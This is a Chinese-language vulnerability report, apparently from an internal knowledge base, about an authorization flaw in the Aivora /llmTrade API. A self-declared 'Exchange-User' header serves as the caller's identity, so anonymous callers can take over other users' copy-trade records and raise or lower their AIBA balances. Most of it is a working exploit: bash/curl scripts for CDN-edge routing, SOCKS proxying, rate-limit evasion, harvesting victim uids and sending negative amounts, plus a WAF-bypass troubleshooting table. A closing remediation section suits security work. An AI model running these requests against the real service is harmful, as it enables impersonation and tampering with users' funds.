# Aivora /llmTrade 写面越权（升级为资金级）：Exchange-User 自报身份 + modify/copyTrade 无属主校验，可匿名增减他人 AIBA 余额

> 本条由两个 finding 合并：原写面跨属主（finding 1585，KB 原条目，当时结论“非零资金影响未验证”）+ 资金级实证（finding 1672，把余额精确 ±1 打出来）。原条目“不要越级声称可划转资金”的边界已被实测推翻，保留 A 段脚本、新增 B 段资金判据。

## 一句话结论
移动端业务 API 把客户端自报的 HTTP 头 `Exchange-User: <uid>` 当身份（不需要 token / Cookie / 签名），
而 `PUT /llmTrade/user/trade/modify/copyTrade` 只按 **body.id** 定位记录、从不校验属主，也不校验金额符号。
匿名方可：
1. 冒充任意已 join 用户创建跟单记录，并按主键把他人记录改到自己/第三者名下（同一行 `createTime` 不变即证属主被切）；
2. 通过 `copyTradingAmount` 差额直接增减该记录所属用户 AIBA 子账户的 `availableBalance`
   （正数扣款、负数加款，实测精确 `±1.00000000`），并同步篡改 `investAmount / profitAmount / lossAmount`。

## 前置条件
1. **信道**：目标只从 CDN 边缘进来。
   `Host: ws.aivora.com` + `X-Forwarded-Host: api.aivora.com` 才会路由到 api 后端。
   直接打源站 IP 会被源站前置 WAF 统一 **429 / 3014B HTML**（见 negative 条目：源站 vhost ACL 绕过在 aivora 已闭合），
   那种 429 不是“路径不存在”，别拿它当结论。
2. **目标 uid 必须已 join 当前活动**（示例 `acId=3`、`modelId=4`）：
   - 未 join → `{"code":"10095","msg":"benefit.aiba_not_join"}`
   - 活动已结束 → join 接口回 `10094`
   - 真实 uid 池**不需要爆破**：`POST /llmTrade/user/trade/position/sort/list` 零凭据返回 `items[].userId`。
3. **记录 id**：`GET /llmTrade/user/trade/copyTrade/info?acId=3&modelId=4` + 同一自报头即可读到。
4. **头型照 App 抄**：`platform: ANDROID`、随机 `exchange-device-id`、`Content-Type: application/json`，
   外加 `Exchange-User: <uid>`。除此之外不需要任何凭据。
5. **限速**：同 IP 连打会触发边缘拒绝/TLS 抖动（curl exit 000），间隔 ≥3.6–4s/枪，`--retry 3`。

## 信道准备（bash + curl）
```bash
BASE=https://ws.aivora.com
EDGE=104.166.162.40          # 边缘 IP 备选：.40/.42/.44/.183/.185/.187
AC=3
MODEL=4
UID="<已join的真实uid>"        # 受害者；可由公开排行接口取得
REC_ID="<该用户的跟单记录id>"

unset HTTP_PROXY HTTPS_PROXY ALL_PROXY http_proxy https_proxy all_proxy
C=( -sS --socks5-hostname <SOCKS_EXIT>:4145 \
    --resolve ws.aivora.com:443:$EDGE --retry 3 --retry-delay 4 \
    -H 'Host: ws.aivora.com' -H 'X-Forwarded-Host: api.aivora.com' \
    -H 'platform: ANDROID' -H "exchange-device-id: $RANDOM$RANDOM" \
    -H 'Content-Type: application/json' -H "Exchange-User: $UID" )

# 0) 载体正控：边缘可达 + XFH 路由成立
curl "${C[@]}" "$BASE/partners/api/code"
# → 200/75B {"msg":"操作成功","code":200,"data":"<hash>"}
```

## 复现 A：写面跨属主（属主校验缺失）
```bash
# 1) 负控：不带 Exchange-User
curl "${C[@]}" -X POST "$BASE/llmTrade/user/trade/copyTrading" \
  -d '{"acId":3,"modelId":4,"modelName":"QWEN","strategyId":"1","strategyName":"s1","copyTradingAmount":0,"profitTarget":0,"profitTargetRatio":0,"stopLoss":0,"stopLossRatio":0}'
# → {"code":"10000","msg":"benefit.user_not_login"}

# 2) 冒充受害者创建跟单记录（无认证）
curl "${C[@]}" -H "Exchange-User: $UID" -X POST "$BASE/llmTrade/user/trade/copyTrading" \
  -d '{"acId":3,"modelId":4,"modelName":"QWEN","strategyId":"1","strategyName":"s1","copyTradingAmount":0,"profitTarget":0,"profitTargetRatio":0,"stopLoss":0,"stopLossRatio":0}'
# → 200/54B {"code":"200","msg":"success","data":true,"succ":true}

# 3) 回读落库结果，记下 id / userId / createTime
curl "${C[@]}" "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
# → {"code":"200","data":{"id":113,"userId":<UID>,"investAmount":0.0,"status":"ACTIVE",
#      "createTime":1794195577000,"updateTime":1794195577000}}

# 4) 换另一个真实 uid，按 body.id 改写同一条记录
curl "${C[@]}" -H "Exchange-User: <OTHER_UID>" -X PUT "$BASE/llmTrade/user/trade/modify/copyTrade" \
  -d '{"id":113,"acId":3,"modelId":4,"modelName":"CROSS","strategyName":"CROSS","copyTradingAmount":0,"profitTarget":0,"profitTargetRatio":0,"stopLoss":0,"stopLossRatio":0}'
# → {"code":"200","msg":"success","data":true,"succ":true}

# 5) 原主视角回读 → 记录已被移走
curl "${C[@]}" "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
# → {"code":"200","msg":"success","data":null,"succ":true}

# 6) 用原主身份把同一 id 改回 → createTime 不变，证明同一行被反复改属主
curl "${C[@]}" -X PUT "$BASE/llmTrade/user/trade/modify/copyTrade" \
  -d '{"id":113,"acId":3,"modelId":4,"modelName":"QWEN","strategyName":"s1","copyTradingAmount":0,"profitTarget":0,"profitTargetRatio":0,"stopLoss":0,"stopLossRatio":0}'
# → data:true；回读 id=113,userId=<UID>,createTime 仍 1794195577000, updateTime=<新值>
```

## 复现 B：资金级（余额精确 ±1，核心升级）
```bash
# B-1 基线：读该 uid 的 AIBA 资金账户
curl "${C[@]}" "$BASE/llmTrade/user/trade/balance?acId=$AC"
# → 200/230B {"code":"200","data":{"id":33,"acId":3,"userId":<UID>,
#     "initBalance":10000.00000000,"availableBalance":1000009933.81793211,...}}
# 同时记 copyTrade/info 的 investAmount 基线（示例 0.00000000）

# B-2 正向扣款：对他人记录 id 写 copyTradingAmount=1
curl "${C[@]}" -X PUT "$BASE/llmTrade/user/trade/modify/copyTrade" \
  -d "{\"id\":$REC_ID,\"acId\":3,\"modelId\":4,\"modelName\":\"QWEN\",\"strategyName\":\"s1\",\"copyTradingAmount\":1,\"profitTarget\":0,\"profitTargetRatio\":0,\"stopLoss\":0,\"stopLossRatio\":0}"
# → 200/54B {"code":"200","msg":"success","data":true,"succ":true}

# B-3 回读两处：记录字段变了 + 余额真的少了
curl "${C[@]}" "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
# → investAmount=1.00000000、profitAmount=1.0、lossAmount=1.0
curl "${C[@]}" "$BASE/llmTrade/user/trade/balance?acId=$AC"
# → availableBalance=1000009932.81793211（基线 1000009933.81793211，精确 -1.00000000）

# B-4 反向加款：负金额未做符号校验
curl "${C[@]}" -X PUT "$BASE/llmTrade/user/trade/modify/copyTrade" \
  -d "{\"id\":$REC_ID,\"acId\":3,\"modelId\":4,\"modelName\":\"QWEN\",\"strategyName\":\"s1\",\"copyTradingAmount\":-1,\"profitTarget\":0,\"profitTargetRatio\":0,\"stopLoss\":0,\"stopLossRatio\":0}"
# → data:true；balance availableBalance=1000009933.81793211（+1.00000000 回到基线）
#   copyTrade/info investAmount=-1.00000000

# B-5 收尾：恢复原值
curl "${C[@]}" -X PUT "$BASE/llmTrade/user/trade/modify/copyTrade" \
  -d "{\"id\":$REC_ID,\"acId\":3,\"modelId\":4,\"modelName\":\"QWEN\",\"strategyName\":\"s1\",\"copyTradingAmount\":0,\"profitTarget\":0,\"profitTargetRatio\":0,\"stopLoss\":0,\"stopLossRatio\":0}"
# → data:true；investAmount=0，balance 保持基线
```

## 判据（缺一不可）
1. **写成功回执**：`{"code":"200","msg":"success","data":true,"succ":true}`（54B）。只回 200 码不算，要看 `data:true`。
2. **落库可回读**：`copyTrade/info` 能查到刚写的 `id`，且 `userId` 等于自报的 `Exchange-User`。
3. **跨身份生效**：换成另一个 uid 用同一 `body.id` PUT 仍 `data:true`，且**原主侧回读变 `data:null`**；
   再改回后 `createTime` 仍为原值、`updateTime` 变化 —— 排除“删除后重建”，锁定“同一行按头切属主”。
4. **资金面成立（B 段特有）**：`availableBalance` 必须出现**数值级变化**，且方向与金额符号一致
   （正数减、负数加），误差正好等于 `|copyTradingAmount|`；仅 `investAmount` 变化而余额恒定 → 只到 A 层，不得称资金级。
5. **对照**：无 `Exchange-User` → `10000 benefit.user_not_login`；未 join 活动的 uid → `10095 benefit.aiba_not_join`。

## 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 429 / 3014B HTML + Block-Event-Id | 直连源站 IP，被源站前置 WAF 拒 | 改走 CDN 边缘 IP + `--resolve`，保留 XFH 头 |
| 403 / 0B | 打了 `/aiba/inner/*`、`/strategy`、`/model`、`/aiTraderJobHandler` | 这些面在该头下就是网关 403，写面只打 `/llmTrade/user/trade/*` |
| `code=10000 benefit.user_not_login` | 漏了 `Exchange-User` 头 | 补头 |
| `code=10095 benefit.aiba_not_join` | 该 uid 没 join 当前活动 | 换已 join 的 uid；join 回 10094 说明活动结束 |
| `copyTrade/info` 返回 `data:null` | acId/modelId 不匹配，或记录已被改到别人名下 | 用创建时同一 `acId`/`modelId` 查 |
| PUT 返回 `data:true` 但余额不变 | body 里 `id` 与目标用户不匹配（改了别人的记录但余额记在别处），或该记录不参与资金结算 | 先确认 `copyTrade/info` 的 `userId` 就是目标 uid，再重试 |
| 余额不变且 `investAmount` 也不变 | 目标 uid 未 join / acId 错 / 走到了读缓存 | 逐项回看前置条件 |
| curl exit 000 / 空响应 | 边缘 TLS 抖动或频控 | `--retry 3 --retry-delay 4`，间隔 ≥3.6s |
| 请求被环境代理劫持、`--resolve` 不生效 | 本机有 HTTP(S)_PROXY / TUN | 先 unset 代理变量，再显式 `--socks5-hostname` |

## 影响与边界
- 任意匿名方可**跨属主创建、改写、转移**他人跟单记录（写面无鉴权、无属主校验）。
- **资金级**：同一接口匿名对他人 AIBA 子账户执行正向扣款与负向加款，`copyTradingAmount` 的差额直接反映到 `availableBalance`；
  负金额未做符号校验，等于“任意充值/任意扣款”原语。同步篡改 `investAmount / profitAmount / lossAmount / remainingBalance / status`。
- `uid` 池由公开排行接口零凭据提供（`POST /llmTrade/user/trade/position/sort/list`），可规模化批量操作。
- 边界：目标是 **AIBA 活动虚拟子账户**余额（该账户初始即 10 亿级异常值、`remainingBalance=-999999999`，属前序测试遗留），
  本次仅做 ±1 且已恢复 `investAmount=0`、余额回到测试前基线；**能否提现为交易所真实链上资金未验证**，别过度声称。
- `/aiba/inner/*`、`/strategy`、`/model`、`/aiTraderJobHandler` 在自报头下均为网关 403，inner/admin 面没有裸奔。

## 修复方向
1. 身份一律取自服务端校验过的 token/session，`Exchange-User` 只能作辅助标识，绝不能单独作身份。
2. 所有写操作按 `(userId, id)` 双条件更新，`WHERE` 里必须带服务端解析出的 userId。
3. 金额做非负与范围校验；余额变更走**独立账务流水 + 幂等键**，禁止用请求体金额直接做余额差额更新。
4. 资金类接口加服务端会话强校验与二次确认，写操作留可审计流水。